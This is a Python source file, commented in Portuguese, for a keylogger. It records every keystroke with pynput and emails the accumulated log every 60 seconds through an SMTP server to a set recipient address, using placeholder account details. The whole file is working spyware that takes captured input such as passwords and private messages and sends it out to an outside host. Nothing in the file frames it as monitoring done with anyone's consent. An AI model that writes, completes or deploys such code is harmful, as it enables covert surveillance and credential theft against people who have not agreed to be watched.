#0. Importa as bibliotecas usadas para capturar teclas e enviar o log por e-mail.
from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

# Configuracoes de acesso usadas pelo envio de e-mail.
# Substitua os valores pelos dados reais da conta antes de executar o programa.
email_origem = "teste@email.com"
email_destino = "teste1@email.com"
senha_email = "chave_de_acesso"

# Inicializa o armazenamento temporario das teclas.
log = ""

# Conjunto de teclas modificadoras que nao devem ser adicionadas ao log.
IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
}

#1. Envia o conteudo acumulado e agenda o proximo envio periodico.
def enviar_email():
    global log
    if log:
        # Cria uma mensagem de texto com o conteudo do log.
        msg = MIMEText(log)
        msg['Subject'] = "Dados capturados pelo keylogger"
        msg['From'] = email_origem
        msg['To'] = email_destino

        try:
            # Conecta ao servidor SMTP, ativa TLS e autentica a conta.
            server = smtplib.SMTP('smtp.email.com', 587)
            server.starttls()
            server.login(email_origem, senha_email)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print(f"Erro ao enviar email: {e}")

        # Limpa o conteudo enviado para evitar repetir os dados no proximo e-mail.
        log = ""

    # Agenda outra verificacao mesmo quando nao houver novo conteudo.
    timer = Timer(60, enviar_email)
    timer.start()

#2. Registra cada tecla pressionada no log em memoria.
def on_press(key):
    global log
    try:
        # Teclas normais possuem key.char e sao adicionadas diretamente ao log.
        log += key.char
    except AttributeError:
        # Teclas especiais nao possuem key.char e sao tratadas por enum.
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.tab:
            log += "\t"
        elif key == keyboard.Key.backspace:
            log += "[<]"
        elif key == keyboard.Key.esc:
            log += " [ESC] "
        elif key in IGNORAR:
            pass
        else:
            pass  # Ignora teclas modificadoras ou especiais nao configuradas.

#3. Inicia o listener do teclado e ativa o envio automatico periodico.
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()